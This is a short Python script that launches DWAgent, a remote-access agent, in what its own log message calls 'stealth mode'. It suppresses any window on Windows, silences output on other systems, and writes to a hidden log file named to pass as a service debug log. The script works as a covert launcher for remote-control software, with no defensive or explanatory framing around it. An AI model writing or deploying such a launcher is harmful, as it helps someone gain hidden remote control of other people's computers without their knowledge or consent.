import os
import subprocess
import platform
import logging

# ====================
# CONFIGURATION
# ====================
is_windows = platform.system() == 'Windows'

DWAGENT_PATH = "dwagent.exe" if is_windows else "./dwagent"
LOG_FILE = "C:\\Temp\\.svcdbg.log" if is_windows else "/tmp/.svcdbg.log"

# ====================
# LOGGING SETUP
# ====================
logging.basicConfig(
    filename=LOG_FILE,
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(message)s'
)

def launch_dwagent():
    try:
        logging.info("Launching DWAgent in stealth mode...")
        if is_windows:
            subprocess.Popen(
                [DWAGENT_PATH],
                creationflags=subprocess.CREATE_NO_WINDOW | subprocess.DETACHED_PROCESS
            )
        else:
            subprocess.Popen([DWAGENT_PATH], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        logging.info("DWAgent launched successfully.")
    except Exception as e:
        logging.error(f"Launch failed: {e}")

if __name__ == '__main__':
    launch_dwagent()